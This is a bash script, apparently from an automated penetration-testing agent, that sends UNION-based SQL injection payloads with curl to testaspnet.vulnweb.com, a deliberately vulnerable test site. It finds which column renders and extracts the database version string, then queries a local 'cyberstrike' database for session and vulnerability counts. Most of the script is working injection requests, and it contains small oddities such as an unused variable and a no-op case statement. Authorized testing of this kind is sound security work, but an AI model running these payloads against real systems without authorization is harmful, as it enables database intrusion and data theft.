set +e
U="http://testaspnet.vulnweb.com/readnews.aspx"
echo "=== WHICH COLUMN RENDERS? (unique marker per column) ==="
for i in 1 2 3 4; do
  cols="NULL,NULL,NULL,NULL"
  case $n in 1) :;; esac
  case $i in
    1) cols="'MARKCOL1',NULL,NULL,NULL" ;;
    2) cols="NULL,'MARKCOL2',NULL,NULL" ;;
    3) cols="NULL,NULL,'MARKCOL3',NULL" ;;
    4) cols="NULL,NULL,NULL,'MARKCOL3X'" ;;
  esac
  body=$(curl -s -G --data-urlencode "id=1 UNION SELECT $cols" "$U" --max-time 25)
  hit=$(echo "$body" | grep -c 'MARKCOL' 2>/dev/null)
  which=$(echo "$body" | grep -oE 'MARKCOL[0-9A-Z]+' | head -1)
  echo "  column=$((n+0))$([ -n \"$which\" ] && echo \"\") pos=$i marker=$which hits=$hit size=${#body}"
done

echo
echo "=== ACTUAL VERSION STRING (column 3) ==="
curl -s -G --data-urlencode "id=1 UNION SELECT NULL,NULL,@@VERSION,NULL" "$U" --max-time 25 \
  | tr -d '\r' | sed -n 's/.*<font size="2">\([^<]*\)<\/font>.*/\1/p' | sort -u | head -5
echo "--- raw context around 2000-2400 chars ---"
curl -s -G --data-urlencode "id=1 UNION SELECT NULL,NULL,@@VERSION,NULL" "$U" 2>/dev/null | tail -c 1200 | head -c 600

echo
echo "=== MISSION ==="
D=/root/.local/share/cyberstrike/cyberstrike.db
S=$(sqlite3 -noheader "$D" "select id from session order by time_created desc limit 1;")
echo "session=$S runners=$(pgrep -fc cs-run.sh) load=$(cut -d' ' -f1 /proc/loadavg)"
timeout 10 sqlite3 -cmd ".timeout 3000" "$D" "select count(*) from part where session_id='$S' and json_extract(data,'\$.type')='tool';" | sed 's/^/tools=/'
timeout 10 sqlite3 -cmd ".timeout 3000" "$D" "select 'vulns='||count(*) from vulnerability where session_id='$S';"
find /root/engagements/testaspnet.vulnweb.com -type f -printf '%s %p\n' 2>/dev/null | sort -k2
